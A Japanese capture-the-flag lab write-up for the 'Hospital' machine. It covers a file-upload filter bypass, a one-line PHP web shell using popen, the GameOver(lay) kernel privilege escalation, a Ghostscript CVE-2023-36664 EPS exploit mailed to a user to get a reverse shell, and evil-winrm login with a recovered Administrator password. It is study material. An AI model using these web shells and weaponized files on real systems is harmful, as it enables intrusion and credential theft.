# Hospital

| | |
|---|---|
| OS | Windows + Linux (dual-OS) |
| Difficulty | Medium |
| 攻略日 | 2026-06 |
| 主要テクニック | ファイルアップロードのフィルタ回避RCE / GameOver(lay) カーネル権限昇格 / Ghostscript (CVE-2023-36664) によるピボット / 平文Administrator認証情報 |

## Recon

443 は roundcube ベースの Hospital Webmail、8080 は PHP 製の患者ポータル。対象は Linux VM（8080）と Windows ホスト（Webmail/RDP）の二層構成。

![](../img/Hospital_01.png)

## Foothold（Linux VM）

### アップロードフィルタ回避 → Webシェル

8080 のポータルはアカウント登録でき、ログイン後「医療記録のアップロード」がある。PHPサイトなので Web シェルを狙うが、`.php` 拡張子は弾かれる。`.phar` 等の代替拡張子でアップロードし、`/uploads/` から実行。

`disable_functions` に `exec`/`system` 等が指定されていたため、`popen`+`fread` でコマンド実行する。

```php
<?php echo fread(popen($_REQUEST['cmd'],"r"),1000000); ?>
```

これでリバースシェル（`www-data`）を取得。

![](../img/Hospital_20.png)

> 補足: `disable_functions` で `system`/`exec` が無効でも、`popen`/`proc_open`/`passthru` など別経路が残っていれば実行できる。関数ブラックリストは漏れやすい。

### GameOver(lay) で Linux root

カーネルは Ubuntu 5.19.0-35。OverlayFS の権限昇格 **GameOver(lay) (CVE-2023-2640 / CVE-2023-32629)** が刺さる。

```
$ unshare -rm sh -c "mkdir l u w m && cp /u*/b*/p*3 l/; ..."  # PoCでSUIDバイナリ作成
# id -> uid=0(root)
```

root で `/etc/shadow` を取得し、`drwilliams` の sha512crypt ハッシュを hashcat でクラック（`-m 1800`）。

```
drwilliams:<REDACTED>
```

## Privilege Escalation（Windowsへピボット）

### Ghostscript RCE (CVE-2023-36664) で drbrown

`drwilliams` の認証情報で 443 の Webmail（roundcube）にログイン。受信箱に drbrown から「`.eps` ファイルで図を送ってほしい」という旨のメールがある。

Ghostscript の **CVE-2023-36664**（`.eps`/PostScript のパイプ記法によるコマンドインジェクション）で悪意ある `.eps` を作成し、返信に添付して送る。drbrown がそれを開くと Windows 側でコマンドが実行される。

```
# CVE-2023-36664 で .eps を生成（リバースシェルを埋め込む）
python3 CVE_2023_36664_exploit.py -g -p "<revshell>" -x eps -o exploit.eps
```

drbrown のシェルを取得。

![](../img/Hospital_12.png)

> 補足: Ghostscript は EPS/PS 内の `%pipe%` 記法で外部コマンドを実行できてしまう。画像変換を自動で行うアプリ（メール・サムネイル生成等）に細工ファイルを食わせる古典的なRCE経路。

### 平文 Administrator → root

drbrown でログインすると、RDP の自動ログイン設定等に Administrator のパスワードが平文で残っている。これで evil-winrm 接続。

```
$ evil-winrm -i 10.129.229.189 -u Administrator -p '<REDACTED>'
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
hospital\administrator
```

## Lessons Learned

- アップロード制限は拡張子・MIMEの両面で漏れやすい。`disable_functions` も `popen`/`proc_open` 等で回避できる。
- カーネルバージョンを確認し、該当する権限昇格（GameOver(lay) 等）を当てる。
- 画像・ドキュメント変換を自動実行するアプリには、細工ファイル（Ghostscript EPS 等）でのRCEを狙う。メールで送りつける経路も有効。
- Windows は RDP 自動ログインや設定ファイルに平文認証情報が残りがち。foothold 後は認証情報の平文保存を探す。
